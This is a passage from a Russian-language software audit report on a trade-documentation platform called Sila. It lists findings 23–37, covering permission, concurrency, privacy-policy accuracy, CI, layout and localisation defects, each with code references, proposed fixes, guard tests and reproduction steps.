- **Готово, когда:** `repro/FD/bank-seats.test.ts`, тест «its lead is not 'your part is done' before its part began»: до исправления падает, после проходит; страж проходит
- **Основание:** UCP 600 ст. 2 (определения «nominated bank», «presentation»), ст. 12; URC 522 ст. 3 (a) (remitting bank). Тексты ICC, по публикациям ICC 600 и 522; онлайн не открывались, поэтому формулировки норм в карточке общие.
- **Внесено:** `1857194e` (30.11.2026, «Every file led and told by the act table alone (PROCESS-MODEL step 5)») — строка `finished` в `leadAct`
- **Размер:** M

## `web/src/lib/sila/policy.ts` · `messageable`

### 23. FD-04 (средняя): Переписка между продавцом и банком, через который он представляет документы, закрыта; банку продавца показано «Переписка сохранена. Вы больше не работаете вместе по этому досье»

- **Где:** Продавец → досье → «Сообщения»; банк продавца → досье → «Сообщения»
- **Что не так:** Обход S-14 и S-15: в досье у банка продавца «Переписка сохранена. Вы больше не работаете вместе по этому досье». Ядро: `messageable(st, "izmir", <банк-ремитент>, SF-26-0405)` и обратное = `[false, false]` (`repro/FD/bank-seats.test.ts`, второй тест).
- **Правило:** `web/src/lib/sila/policy.ts:559 messageable`: банку разрешено писать только в паре с импортером (`[from, to].includes(s.importer)`); `isParty` банка продавца не включает, поэтому пара «продавец — его банк» не проходит ни одной ветки. Так для любого банка продавца на любом досье.
- **Код (все места):** `web/src/lib/sila/policy.ts:559`, `web/src/lib/sila/policy.ts:556`
- **Функции:** messageable
- **Те же файлы правят:** RL-07, FD-10, SR-19
- **Исправление:** `policy.ts messageable`: `const banking = ([from, to].includes(s.importer) || [from, to].includes(s.exporter) && [from, to].includes(s.sellerBank ?? "")) && …` (банк продавца — только с продавцом, банк покупателя — с импортером, как сейчас).
- **Страж:** Не нужен отдельно: правило одно, проверяется тестом политики сообщений на всех парах «сторона — банк» демо-данных (`server/test/…messages*`), где пара продавец — `sellerBank` ожидается разрешённой.
- **Воспроизведение:** Стенд 8106 (S-14, S-15), `repro/FD/bank-seats.test.ts` тест 2 (получено `[false, false]`).
- **Готово, когда:** `repro/FD/bank-seats.test.ts` тест «the seller and the bank it presents through may write to each other»: до исправления `[false,false]`, после `[true,true]`
- **Основание:** URC 522 ст. 4 (инкассовое поручение банку-ремитенту), публикация ICC 522; `research/22_FUNCTIONAL_SPEC.md:109` «Message | Companies on the same file».
- **Внесено:** с начала истории клона (`63f140df`, 18.11.2026)
- **Размер:** S

## `server/src/core/persist.ts` · `write`

### 24. SR-05 (средняя): Администратор, добавивший коллегу в двух окнах одновременно, получает четыре человека с одним адресом

- **Где:** компания → Команда → «Добавить» (команда `addMember`)
- **Что не так:** `repro/SR/race.mjs`: e.sokolova в двух сессиях отправляет 10 `addMember` с одним адресом одновременно, у каждой свой ключ. Результат: `added added added added 409:already_on_team ×6`, в `people` четыре строки с одним адресом.
- **Правило:** `server/src/core/persist.ts:57-84 write`: конфликт ловится только для `update` и `delete` (`where version = $2`). Вставка новой строки (человек, запрос, приглашение, строка чек-листа в новой таблице) не конфликтует ни с чем. Значит, любое правило вида «не больше одного X» в `actions.ts` нарушается двумя одновременными командами. Для `addMember` это `actions.ts:6673`, `need(… already_on_team)`.
- **Код (все места):** `server/src/core/persist.ts:57`, `server/src/core/execute.ts:139`, `web/src/lib/sila/actions.ts:6673`
- **Функции:** write, execute, addMember
- **Те же файлы правят:** FD-01, FD-05, FD-11, SR-19, FD-14
- **Исправление:** `server/src/core/execute.ts:139` (транзакция команды): кроме ключа команды взять advisory-блокировку на область, которую команда меняет. Область объявлена в `REGISTRY` (`spec.need` уже знает `orgs`/`shipments`): `pg_advisory_xact_lock(hashtext('org:'+id))` для каждой организации и досье из `need`, в порядке сортировки. Для людей добавить уникальный индекс `people (org, lower(data->>'email')) where not left`.
- **Страж:** `server/test/concurrent-commands.test.ts`: для каждой команды `REGISTRY`, у которой есть отказ вида `already_*`, две одинаковые команды с разными ключами одновременно дают ровно один `changed`
- **Воспроизведение:** Стенд SR, `repro/SR/race.mjs`: «10 at once: added added added added 409:already_on_team …», «people with that address: 4»
- **Готово, когда:** `repro/SR/race.mjs` печатает один `added` и `people with that address: 1`
- **Основание:** `docs/adr/0003-commands-through-the-core.md` (команда как одна транзакция)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** M

## `web/src/lib/legal.ts`

### 25. SR-07 (средняя): Политика говорит участникам, что сотрудники Sila и таможни входят со вторым фактором, а они входят по одному паролю

- **Где:** /privacy (раздел о безопасности); вход Keycloak
- **Что не так:** `legal.ts:162`: «Sila's staff and customs officers sign in with a second factor». В realm шаг второго фактора условный: `sila second factor` CONDITIONAL с `conditional-user-configured`, только для тех, кто его настроил. Колбэк создаёт каждую сессию с `mfaDone: true` (`oidc.ts:223`). На стенде a.grigorieva (администратор Sila) вошла по паролю, а `/api/auth/me` вернул `mfa {enabled:false, done:true}`. `docs/compliance/SECURITY.md:14`: «a second factor offered to everyone and required of no one (the owner's decision)».
- **Правило:** Текст `legal.ts:162` расходится с решением владельца и с `infra/keycloak/realm-sila.json` (поток `sila forms`). Ни одно правило не сверяет политику с настройкой realm.
- **Код (все места):** `web/src/lib/legal.ts:162`, `server/src/routes/oidc.ts:223`, `infra/keycloak/realm-sila.json`
- **Те же файлы правят:** SR-01, PS-06
- **Исправление:** `web/src/lib/legal.ts:162`: заменить фразу на «a second factor is offered to everyone» (и русский текст). Через каталог сообщений, если текст там.
- **Страж:** Не нужен (текст)
- **Воспроизведение:** Стенд SR: вход a.grigorieva@sila.ru через форму Keycloak без OTP, `/api/auth/me`. `realm-sila.json`
- **Готово, когда:** /privacy не утверждает обязательного второго фактора, либо вход a.grigorieva без настроенного OTP требует его настройки
- **Основание:** 152-ФЗ ст. 18.1 ч. 2 (опубликовать документ о мерах); решение владельца в `SECURITY.md:14`
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** S; ждёт: SR-01 (тот же текст политики)

## `web/src/lib/sila/tariff.ts` · `lineName`

### 26. PS-04 (средняя): Турецкий поставщик открывает ссылку на английском и видит товары «Двутавры: с параллельными полками», «Швеллеры: высотой 80 мм или более…»

- **Открывает снова:** A5-08
- **Где:** поставщик по ссылке `/request/?t=…` на английском (товары заказа); английские библиотеки брокера и таможни; везде, где товар назван по строке тарифа
- **Что не так:** `lineName` при наличии `desc.ru` возвращает `ruBi(ruLineName(l))`, а `ruBi` = `{ en: x, ru: x }` (`tariff.ts:815`). Английское название равно русскому у 13 294 из 13 294 строк.
- **Правило:** `web/src/lib/sila/tariff.ts:828 lineName` (строка 829) и `:815 ruBi`. Касается каждой строки тарифа на каждом английском экране, в письме и в PDF.
- **Код (все места):** `web/src/lib/sila/tariff.ts:828`, `web/src/lib/sila/tariff.ts:815`
- **Функции:** lineName, ruBi
- **Исправление:** `tariff.ts:829`: `if (l.desc.ru !== undefined) return { en: <английское название из desc.en по прежнему правилу>, ru: ruLineName(l, uncut) }`.
- **Страж:** `repro/PS/PS-04.test.ts`: ни у одной строки английское название не содержит кириллицы.
- **Воспроизведение:** `repro/PS/PS-04.test.ts` (красный: 13 294 из 13 294); на экране `/request/?t=izm-7f3k2` en
- **Готово, когда:** `repro/PS/PS-04.test.ts`: было `englishNameInRussian: 13294`, станет 0
- **Основание:** Правило проекта: каждый текст на каждом языке продукта (CLAUDE.md, «One sentence per meaning … in every language»); решение A5-08 первого аудита.
- **Внесено:** `314762c0`, 23.11.2026, «Russian tariff in use: ТН ВЭД ЕАЭС codes, ЕТТ rates, Russian names». Исправления A5-08 (`9bdf5483`, `31a9b26a`, `e6de595b`) правили `goodsName`, не `lineName`.
- **Поправка проверяющего (обязательна):** Исправление заменено на исправление FD-07: строка тарифа хранит только русский текст (tariff.ts:195 said: d.source.lang==='ru' → en = x[1]||x[0]), поэтому desc.en тоже русский и «брать desc.en, как до 314762c0» не работает. Английское название — название товарной позиции на английском (l.heading.en, есть у 1228 из 1228 позиций) с кодом. Читатели из FD-07 добавлены: party-cards.ts:168, requests-card.ts:79, client-page.ts:46. FD-07 влит сюда.
- **Размер:** S

## `web/src/components/sila/checklist.tsx` · `ListQuestion`

### 27. PS-05 (средняя): Импортер на телефоне не видит кнопку «Товар не относится к этой продукции»: она за правым краем экрана

- **Открывает снова:** A5-07 (тот же класс: исправлены два места, не класс)
- **Где:** импортер (и брокер, тот же компонент) → досье с товаром из перечня технического регламента, код которого не решает вопрос → «Документы» → «Перечни технических регламентов…» → кнопки «Товар относится…» и «Товар не относится…»
- **Что не так:** Пара кнопок лежит в `div` с `flex shrink-0` без переноса. На 390 px ширина 551 px (ru) и 470 px (en), страница прокручивается вбок на 198 и 117 px (SF-26-0389). Обход не нашёл этого, потому что не открывает вкладки. Нашёл проход нового вопроса о перевозке.
- **Правило:** `web/src/components/sila/checklist.tsx:594 ListQuestion`, строка 612 (`<div className="flex shrink-0 gap-1.5">`). Касается каждого досье с вопросом о перечне, на каждом телефоне.
- **Код (все места):** `web/src/components/sila/checklist.tsx:594`
- **Функции:** ListQuestion
- **Исправление:** `checklist.tsx:612`: `flex flex-wrap gap-1.5 sm:shrink-0` (или кнопки в столбец на `max-sm`).
- **Страж:** Класс не доказан: обход проверяет ширину только открытой вкладки. Предлагаю один страж на класс. Живой набор ширины 390 px (`web/tests/e2e-live/phone.cjs`) открывает каждую вкладку (`role=tab`) и каждый `details` на странице досье каждой стороны и проверяет `scrollWidth ≤ innerWidth`. Дополнительно — правило линтера: у flex-ряда с `shrink-0`, в котором больше одной кнопки, есть `flex-wrap`.
- **Воспроизведение:** `repro/PS/PS-stand.cjs` (FAIL PS-05: 198 px ru, 117 px en); элемент найден по `getBoundingClientRect` (`run/wide.cjs`)
- **Готово, когда:** `repro/PS/PS-stand.cjs`: было «FAIL PS-05 … 198 px», станет «PASS PS-05 … 0 px» в ru и en
- **Основание:** CLAUDE.md, «Design»: экран рабочий; решение A5-07 первого аудита (экраны не шире 390 px)
- **Внесено:** `4a3cc755`, 07.12.2026, «QA5: permits by the document the law names, conformity per regulation…»
- **Размер:** S

## `web/src/lib/faq.ts`

### 28. PS-06 (средняя): FAQ называет хостинг Render и Neon, а политика конфиденциальности обещает серверы в России и тут же пишет о Gmail

- **Где:** гость → `/faq` («Где размещена Sila…»), `/platform/security`; `/privacy`
- **Что не так:** `faq.ts:103` и `/platform/security`: «Sila работает на хостинге…: Render для приложения и Neon для базы данных». `legal.ts:127` (политика): «Персональные данные участников в России записываются, хранятся и обрабатываются на серверах в России и не передаются сервисам за рубежом: почта отправляется через почтовый сервер в России». `legal.ts:105` той же политики: «Только в тестовой песочнице… Sila отправляет свои письма… через Gmail API». Песочница принимает регистрации людей с их e-mail, и `config.ts:289` разрешает в ней Gmail.
- **Правило:** `web/src/lib/faq.ts:103`; `web/src/app/platform/security/page.tsx:30`; `web/src/lib/legal.ts:105` и `:127`.
- **Код (все места):** `web/src/lib/faq.ts:103`, `web/src/app/platform/security/page.tsx:30`, `web/src/lib/legal.ts:105`, `web/src/lib/legal.ts:127`, `server/src/config.ts:289`
- **Те же файлы правят:** SR-01, PS-07, SR-07, SR-17
- **Исправление:** Хостинг сделать одним сообщением каталога, которое читают `faq.ts`, `security/page.tsx` и `legal.ts`. Его текст решает владелец по факту размещения.
- **Страж:** `repro/PS/PS-06.test.ts` как тест текстов: политика и FAQ не называют одновременно зарубежный хостинг и «серверы в России».
- **Воспроизведение:** `repro/PS/PS-06.test.ts` (2 красных); тексты на экране (`run/shoot.cjs`)
- **Готово, когда:** `repro/PS/PS-06.test.ts`: было 2 красных, станет 2 зелёных
- **Основание:** 152-ФЗ ст. 18 ч. 5 в ред. 23-ФЗ от 28.02.2025: запись, систематизация, накопление, хранение… персональных данных граждан РФ с использованием баз данных за пределами РФ не допускаются. Прочитано на consultant.ru, garant.ru, normativ.kontur.ru (неофициально), 14.12.2026.
- **Внесено:** FAQ и страница безопасности: `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation». Обе фразы политики: `94e2d423`, 08.12.2026, «Audit A6-08 B-38 L1-12 B-40 B-39: …»
- **Размер:** S; ждёт: SR-01: текст по факту размещения

## `.github/workflows/scenario.yml`

### 29. SR-08 (средняя): Недельный A–Z и ночная нагрузка ничего не говорят о коде, который работает на sila-ru

- **Где:** система выпуска (`.github/workflows/scenario.yml`, `load.yml`)
- **Что не так:** A–Z: 4 запуска (22.11, 29.11, 6.12, 13.12), все упали. 13.12 (запуск 49121317039, задание 151103043988): «1-parties: 21 passed, 4 failed», «FAIL <пост прежнего рынка> Customs Clearance: no printed paper for "Signature authentication"». Остальные шаги стоят на тайм-аутах. В `main` остался состав прежнего рынка сценария (`web/tests/e2e-live/scenario/cast.cjs`, `5-breakers.cjs` на `63f140df`). Нагрузка: каждую ночь на том же `63f140df`. На сегодняшнем коде SR прогнал цели `load.yml` на своей копии: 10/с — p95 83 мс, цель выполнена; 100/с — машина занята, без вердикта.
- **Правило:** `scenario.yml` и `load.yml` не задают `ref`. Расписание всегда берёт `main`, а `main` двигается только через ворота выпуска, которые не применялись с 18.11.
- **Код (все места):** `.github/workflows/scenario.yml:53`, `.github/workflows/load.yml`, `web/tests/e2e-live/scenario/cast.cjs`
- **Исправление:** В `scenario.yml` и `load.yml` (в `main`) добавить `actions/checkout` с `ref: claude/happy-euler-oet404`, или переменную репозитория `RELEASE_REF`. Либо выключить расписание, пока `main` стоит. Перенести исправленный состав сценария в ветку, с которой он идёт.
- **Страж:** Не нужен (настройка расписания)
- **Воспроизведение:** `gh api …/actions/runs` (A–Z и Load), журнал `gh api …/actions/jobs/151103043988/logs`; `git grep` имени поста прежнего рынка на `63f140df`; нагрузка: `npm run scale -- prepare --files 500 --people 50`, `npm run load -- run …` на `sila_sr_load_test`, порт 8109
- **Готово, когда:** Следующий плановый A–Z в журнале запусков показывает `head_sha`, равный коммиту sila-ru; или расписание выключено и NEXT-STEPS это говорит
- **Основание:** GitHub Actions: «Scheduled workflows run on the latest commit on the default branch» (docs.github.com, events-that-trigger-workflows#schedule, прочитано по памяти, проверит VF)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** S; ждёт: вопрос владельца 4 (`main` движется только по его слову)

## `docs/NEXT-STEPS.md`

### 30. SR-09 (средняя): Страница для команды неверно описывает, что где работает

- **Где:** `docs/NEXT-STEPS.md` §1 «What runs where»
- **Что не так:** В `docs/NEXT-STEPS.md:12-14` сказано три вещи, и все неверны. (1) sila-ru — «static site… Demo mode: the data lives in the browser». На деле sila-ru отвечает `/api/health` от сервера, с базой `sila_ru` (`c5b7f304`) и реальными брокерами. (2) «The server… Not deployed for Russia». (3) Прогон выпуска «Last passed on 25 November (`beea63d`)». На деле после того прошли прогоны 6, 7, 9, 10, 11, 15 и 17, последний 11.12 на `8dccf039`.
- **Правило:** Страница не обновляется при выкладке. В CLAUDE.md Silatraderussia нет правила обновлять её с каждой выкладкой, в отличие от RELEASES.md в исходном репозитории.
- **Код (все места):** `docs/NEXT-STEPS.md:12`, `docs/NEXT-STEPS.md:13`, `docs/NEXT-STEPS.md:14`
- **Те же файлы правят:** SR-04
- **Исправление:** Переписать таблицу `docs/NEXT-STEPS.md:10-14` и добавить в CLAUDE.md: «each deploy updates NEXT-STEPS §1».
- **Страж:** Не нужен (документ); с SR-16 `/api/health` сам назовёт коммит
- **Воспроизведение:** `GET https://sila-ru.onrender.com/api/health`; `gh api …/actions/runs`; коммит `c5b7f304`
- **Готово, когда:** Таблица §1 совпадает с `/api/health` и журналом запусков
- **Основание:** Задание аудита §6, пункт 4.7
- **Внесено:** `2fbfb6be`, 29.11.2026, «Next steps for the team taking the Russian platform forward» (верно на 29.11; устарело с выкладкой 9.12)
- **Размер:** S

## `web/src/lib/sila/types.ts` · `Shipment`

### 31. FD-08 (низкая): Авиакомпания, железная дорога, автоперевозчик (в том числе второй при перецепке), агент поставщика и агент экспедитора не могут сами дать свои документы: их просят у экспедитора или поставщика

- **Где:** Места S-04, S-06, S-09, S-10, S-11, S-12
- **Что не так:** В досье стороны — это фиксированные поля `Shipment` (`importer`, `exporter`, `forwarder`, `line`, `agent`, `bank`, `sellerBank`, `broker`). Организация вида `carrier` попадает в досье только как морская линия (`s.line`) или её агент в порту (`s.agent`), и только морем (`catalog.ts:277 hasAgent = m === "sea"`). Для авиа, ж/д и авто такой роли нет: строки перевозчика (`M-CMR`, `M-VEHDOC*`, `M-TIRAPPR`, `M-HANDOVER-*`) отдаются экспедитору или поставщику (`engine.ts:232 ownerOf`). Второго автоперевозчика в данных досье нет вовсе. Агента поставщика и агента экспедитора как роли нет. В демо-данных нет ни одного пользователя для S-04, S-06, S-09…S-12.
- **Правило:** `web/src/lib/sila/types.ts:984 Shipment` (закрытый список сторон) и `web/src/lib/sila/workflow/acts.ts:33 Role` (роли таблицы актов): нет роли «перевозчик в этом виде транспорта». Можно лишь «Запросить документ» у любой компании по ссылке (`askDocument`), но строка чек-листа не становится её.
- **Код (все места):** `web/src/lib/sila/types.ts:984`, `web/src/lib/sila/workflow/acts.ts:33`, `web/src/lib/sila/workflow/acts.ts:436`, `web/src/lib/sila/engine.ts:232`, `web/src/lib/sila/catalog.ts:277`, `web/src/lib/sila/catalog.ts:850`
- **Функции:** Shipment, Role, orgIn, ownerOf, hasAgent
- **Те же файлы правят:** FD-01, RL-02, RL-04, FD-02, PS-02, FD-03
- **Исправление:** `types.ts Shipment`: `carriers?: { org: string; leg?: number }[]`; `workflow/acts.ts Role` + `orgIn`: роль `"carrier"`; `engine.ts ownerOf`: владелец `"carrier"` = названный перевозчик, иначе как `"carriage"` (FD-01); `catalog.ts`: строки `M-CMR`, `M-VEHDOC*`, `M-TIR*`, `M-HANDOVER-VEHDOC`, авиа- и ж/д-накладные — владелец `"carrier"`; `catalog.ts:277 hasAgent` не трогать (агент в порту — морская роль).
- **Страж:** Тест таблицы актов: для каждого вида транспорта у каждой строки с владельцем `"carrier"` есть роль, которая её получает, когда перевозчик назван.
- **Воспроизведение:** Чтение `types.ts`, `workflow/acts.ts:436–460 orgIn`, `catalog.ts:277`; демо-данные стенда (`stand-seats.mts`): у видов `carrier` есть только `pearl` (линия) и `gma` (агент), оба на морских досье; обход S-07, S-08.
- **Готово, когда:** Для автодосье с перецепкой можно назвать двух перевозчиков, каждый входит в своё место и видит свои строки; либо строки S-09…S-12 убраны из `SEATS.csv` решением владельца
- **Основание:** ТК ЕАЭС ст. 89 п. 1 (перевозчик представляет документы при прибытии) — по цитате правил `catalog.ts`, у источника проверяет RL; КДПГ ст. 34–35 (последующий перевозчик — участник договора), https://unece.org/DAM/trans/conventn/cmr_r.pdf, прочитано 14.12.2026, официальный текст; `research/22_FUNCTIONAL_SPEC.md` §2 (перевозчики — только морская линия и агент).
- **Внесено:** с начала истории клона (`63f140df`); `hasAgent` только морем: `c38b43cd` (29.11.2026, «The packing list goes out with the invoice; a delivery order only by sea»)
- **Поправка проверяющего (обязательна):** Серьёзность средняя → низкая. Спецификация §2 сознательно оставляет перевозчиками только морскую линию и агента; документы перевозчика доходят через экспедитора или сторону, заключившую перевозку (после FD-01), и через askDocument. Это вопрос объёма для владельца, не нарушение правила продукта.
- **Размер:** L; ждёт: FD-01 (владелец «carriage»); вопрос владельца 3 о составе мест

## `web/src/lib/i18n.ts` · `UNIT_RU`

### 32. RL-08 (низкая): Сводная спецификация и русские экраны пишут «PCE», «KGM», «SET» вместо «шт.», «кг», «компл.»

- **Где:** брокер → досье → Декларация → «Сводная спецификация» (столбец «Ед. изм.», CSV); везде, где строка инвойса выводится через `unitIn`
- **Что не так:** `UNIT_RU` (`i18n.ts:214`) знает pcs, pieces, bags, ctn, boxes, pallets, sets, m, t, kg. `unitIn` возвращает незнакомую единицу как есть, поэтому `unitIn("PCE","ru") = "PCE"` (`repro/RL/RL-08.test.ts`). Тест `road-carriage.test.ts:102` закрепляет `;PCE;` в русском CSV.
- **Правило:** `web/src/lib/i18n.ts:217 unitIn`: каждая единица по Рек. 20, кроме совпадающих по написанию.
- **Код (все места):** `web/src/lib/i18n.ts:214`, `web/src/lib/i18n.ts:217`, `web/src/lib/sila/summary-spec.ts:31`, `web/src/lib/sila/summary-spec.ts:28`, `server/test/road-carriage.test.ts:102`
- **Функции:** UNIT_RU, unitIn
- **Те же файлы правят:** RL-05, PS-01
- **Исправление:** `web/src/lib/i18n.ts:214 UNIT_RU`: добавить коды Рек. 20; поправить ожидание `road-carriage.test.ts:102` на «шт.».
- **Страж:** Не нужен: тест `unitIn` по таблице кодов.
- **Воспроизведение:** `repro/RL/RL-08.test.ts` (красный)
- **Готово, когда:** `repro/RL/RL-08.test.ts` зелёный
- **Основание:** Рекомендация ЕЭК ООН № 20 (unece.org); ОКЕИ ОК 015-94. Практика, не норма ЕАЭС.
- **Внесено:** `b8b16ed8`, 22.11.2026, «Ingest the Russian and EAEU legal corpus, and give the platform Russian»
- **Размер:** S

## `web/src/lib/sila/signals.ts` · `LOOK_CLOSELY`, `customsSees`

### 33. RL-06 (низкая): Таможенник видит в причине сигнала «уровень по опубликованной методике ЕС» вместо основания из права ЕАЭС

- **Где:** таможня → стол → досье → Сигналы → «Значительно ниже цены экспорта в Россию» → причина
- **Что не так:** `valuation.ts:47–51`: порог 0,5 обоснован как «the level of the EU's published method (OLAF…)». `signals.ts:252`: причина для таможни: «уровень по опубликованной методике ЕС». Ссылки на норму ЕАЭС в причине нет.
- **Правило:** `web/src/lib/sila/signals.ts:252` (текст `whose` в `valueReview`) и `web/src/lib/sila/valuation.ts:51 LOOK_CLOSELY`: каждый сигнал `valuation` получает эту причину.
- **Код (все места):** `web/src/lib/sila/signals.ts:252`, `web/src/lib/sila/valuation.ts:51`
- **Функции:** LOOK_CLOSELY
- **Те же файлы правят:** RL-07
- **Исправление:** `signals.ts:252`: заменить `whose` на сообщение каталога с основанием ТК ЕАЭС ст. 325 и ст. 376–378; комментарий `valuation.ts:47` переписать так же (методику ЕС можно оставить как источник числа, но не как основание).
- **Страж:** Не нужен: тест `valueReview` проверяет текст причины.
- **Воспроизведение:** Чтение `valuation.ts:44–56` и `signals.ts:248–256`
- **Готово, когда:** Причина сигнала `valuation` содержит «ТК ЕАЭС ст. 325» и не содержит «ЕС»
- **Основание:** ТК ЕАЭС ст. 313, 325, 376–378 (официальная копия библиотеки, docs.eaeunion.org, текст 2017 г., прочитано 14.12.2026)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Поправка проверяющего (обязательна):** Основание в исправлении: причина сигнала ссылается на ТК ЕАЭС ст. 313 п. 1–3 (контроль таможенной стоимости; признаки недостоверности определяет Комиссия, п. 3), ст. 325 — как форма проверки документов, ст. 376–378 — СУР. Только ст. 325 и 376–378, как в «Исправлении», — не та норма. Методика ЕС может остаться источником числа 0,5, не основанием.
- **Размер:** S

### 34. RL-07 (низкая): По спецификации досье видит «сотрудник поста досье», а в коде — любой сотрудник; два сигнала из §6.3 не существуют

- **Где:** сервер: не на экране (`research/22_FUNCTIONAL_SPEC.md`, комментарии `signals.ts`)
- **Что не так:** (1) §4 строка 151: «An officer at the file's post, or the pre-arrival desk», а `policy.ts:235 customsSees` пускает любого сотрудника таможни на любом посту («their own post is where they start»). (2) §6.3 строка 210 называет сигналы «стоимость за килограмм намного ниже других досье того же поста» и «проверка поставщика (приостановлена, на удержании, ожидает)»; в `signalsOf` их нет: первого нет вовсе, второй сознательно убран (`signals.ts:212–214`). (3) Комментарий `signals.ts:152` называет «a value under the post's level», а `valuation.ts:47` говорит «One level at every post».
- **Правило:** `research/22_FUNCTIONAL_SPEC.md:151` и `:210`; `web/src/lib/sila/signals.ts:152` (комментарий к `signalsOf`)
- **Код (все места):** `web/src/lib/sila/signals.ts:152`, `web/src/lib/sila/signals.ts:155`, `web/src/lib/sila/policy.ts:235`
- **Функции:** customsSees
- **Те же файлы правят:** FD-04, RL-06, FD-10, SR-19
- **Исправление:** `research/22_FUNCTIONAL_SPEC.md:151–153`: «Any customs officer (own post first)». `:210`: убрать два сигнала, которых нет, и перечислить `check-*`, `fileread`, `samefile`, `measure`, `supplier`, `antidumping`, `overvalue`, `valuation`, `approval`, `notice`. `signals.ts:152`: «a value far under the benchmark».
- **Страж:** Не нужен.
- **Воспроизведение:** Чтение спецификации §4 и §6.3, `policy.ts:235`, `signals.ts:148–216`
- **Готово, когда:** Каждый сигнал в §6.3 есть в `signalsOf`, и наоборот; §4 описывает `customsSees`
- **Основание:** Решение владельца в `policy.ts:234` («every officer, at whichever post»); `signals.ts:212–214` (проверка поставщика — не дело таможни)
- **Внесено:** `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation»
- **Размер:** S

## `web/src/lib/sila/link-words.ts` · `orderAnswerWords`

### 35. PS-10 (низкая): Поставщик по ссылке читает «Sea from Aliağa, Izmir, Türkiye, Türkiye to Port of Novorossiysk»

- **Где:** поставщик → `/request/?t=…` → ответ на заказ → «Маршрут» (все 10 демо-досье с местом отправления)
- **Что не так:** `orderAnswerWords` дописывает страну к месту (`listIn([place, COUNTRY[…]])`), а место в демо-данных уже содержит страну (`place: b("Aliağa, Izmir, Türkiye", …)`). В мастере место хранится без страны (`actions.ts:1195`, `place: { en: at.name }`), поэтому дефект виден в демо, а песочница показывает именно его. Заодно русский маршрут собран вне каталога сообщений: «Море: …», «Воздух: …», «Автотранспорт: …».
- **Правило:** `web/src/lib/sila/link-words.ts:223 orderAnswerWords` (строки 225 и 231); данные `web/src/lib/sila/seed.ts:116–207` (`place`).
- **Код (все места):** `web/src/lib/sila/link-words.ts:223`, `web/src/lib/sila/seed.ts:135`
- **Функции:** orderAnswerWords
- **Исправление:** `link-words.ts:225`: не добавлять страну, если место уже кончается её названием (как `catalog.ts:501 orgPlace` делает для городов), либо убрать страну из `place` в `seed.ts`. Маршрут перенести в `msg-catalogue.ts`.
- **Страж:** Не нужен: `repro/PS/PS-10.test.ts`.
- **Воспроизведение:** `repro/PS/PS-10.test.ts` (красный: 10 досье); экран ссылки в en и ru
- **Готово, когда:** `repro/PS/PS-10.test.ts`: было 10 досье, станет 0
- **Основание:** CLAUDE.md «One sentence per meaning»; правило дизайна (текст из практики)
- **Внесено:** `63f140df`, 18.11.2026 (маршрут и места демо); русский вид — `f05de254`, 30.11.2026, «Russian: goods and link words read as Russian practice writes them»
- **Размер:** S

## `web/src/lib/sila/bank-card.ts` · `sellerBankCard`

### 36. FD-10 (низкая): На отменённом досье и на досье, расчёты по которому через банки завершены, у продавца остаётся кнопка выбора своего банка; сервер её действие отклоняет

- **Где:** Продавец → досье (аккредитив или инкассо) → блок банков → «Представить через свой банк» / «Направить через свой банк-ремитент»
- **Что не так:** `repro/FD/seller-bank-button.test.ts`: на SF-26-0415, отменённом (`cancelled`) или с завершёнными расчётами (`bankSettled`), `canNameSellerBank` = `false`, а `sellerBankCard` возвращает карточку без названного банка (кнопка показывается).
- **Правило:** `web/src/lib/sila/bank-card.ts:133 sellerBankCard` проверяет только `org === s.exporter && throughBanks(s)`; правило `policy.ts:738 canNameSellerBank` добавляет `bankingLive(s)` и `person`. Карточка не читает правило.
- **Код (все места):** `web/src/lib/sila/bank-card.ts:133`, `web/src/lib/sila/policy.ts:738`, `web/src/components/sila/bank-space.tsx:401`, `web/src/lib/sila/page-opens.ts:81`
- **Функции:** sellerBankCard, canNameSellerBank
- **Те же файлы правят:** FD-04, RL-07, SR-19
- **Исправление:** `bank-card.ts sellerBankCard`: если `!s.sellerBank && !canNameSellerBank(st, s, a)` — `undefined` (передать `Actor` вместо `org`).
- **Страж:** Не нужен: правило одно, после исправления карточка его читает.
- **Воспроизведение:** `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD seller-bank-button` (2 из 2 падают: `{ rule: false, cardShown: true }`). На экране не проверено.
- **Готово, когда:** `repro/FD/seller-bank-button.test.ts`: до исправления 2 падают, после проходят
- **Основание:** CLAUDE.md, «Working rules»: каждое действие проверяется в `policy.ts`, и его кнопка читает то же правило.
- **Внесено:** `6931cd20` (23.11.2026, «Russia: the act table and its engine, ported from the first platform»)
- **Поправка проверяющего (обязательна):** «Кем внесено»: 63f140df. sellerBankCard при 63f140df проверял только org === exporter и вид оплаты (lc/cad), без bankingLive; 6931cd20 лишь заменил это условие на throughBanks.
- **Размер:** S

## `web/src/lib/sila/desk-page.ts` · `bankRoleWords`

### 37. FD-09 (низкая): У банка в двух ролях на одном досье стол и досье показывают одну роль из двух

- **Где:** Банк (S-19, severny) → стол → SF-26-0415 (аккредитив, товар на имя банка) → строка роли
- **Что не так:** `bankRoleWords(SF-26-0415 с bankHold = severny, "severny")` = «The goods are consigned to you / Товары отгружены на ваше имя» без «Issuing bank / Банк-эмитент» (`repro/FD/bank-seats.test.ts`, третий тест).
- **Правило:** `web/src/lib/sila/desk-page.ts:48 bankRoleWords`: первой проверяется `holdingBank(s) === org`, и возврат сразу; роли `s.bank`/`s.sellerBank` для этого банка не выводятся. Так для любого банка, у которого товар на его имя и есть другая роль.
- **Код (все места):** `web/src/lib/sila/desk-page.ts:48`, `web/src/lib/sila/money.ts:13`, `web/src/lib/sila/desk-page.ts:56`
- **Функции:** bankRoleWords, holdingBank, clientOf
- **Исправление:** `desk-page.ts bankRoleWords`: собирать роль по `s.bank`/`s.sellerBank` и добавлять «товары отгружены на ваше имя», если `holdingBank(s) === org`, через `listBi`.
- **Страж:** Не нужен: одно правило, проверяется тестом `bankRoleWords` на всех сочетаниях ролей (5 ролей × грузополучатель да/нет).
- **Воспроизведение:** `repro/FD/bank-seats.test.ts` тест 3 (падает); стенд 8106, S-13 (severny) на SF-26-0415 после `stand-seats.mts --load`.
